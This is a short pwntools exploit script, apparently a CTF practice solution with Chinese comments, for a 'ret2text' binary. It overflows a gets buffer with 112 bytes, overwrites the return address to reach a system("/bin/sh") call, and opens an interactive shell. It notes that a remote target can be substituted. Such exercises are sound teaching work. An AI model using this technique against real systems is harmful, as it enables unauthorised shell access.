#!/usr/bin/env python3
from pwn import *

context(arch='i386', os='linux', log_level='debug')   # debug 能看到收发的原始字节，第一次调必备

elf = ELF('./ret2text')          # 只是方便取符号，本题没用到，留着当模板
p = process('./ret2text')        # 本地起进程；以后打远程换成 remote('ip', port)

payload  = b'A' * 112            # 0x6c（到 ebp 的距离）+ 4（覆盖 saved ebp 之前先占满）
payload += p32(0x804863a)        # 覆盖 main 的返回地址：mov [esp],"/bin/sh"; call system

p.sendline(payload)              # sendline 会自己补 \n，正好让 gets 返回
p.interactive()                  # 把终端交给你，敲 id / pwd 验证
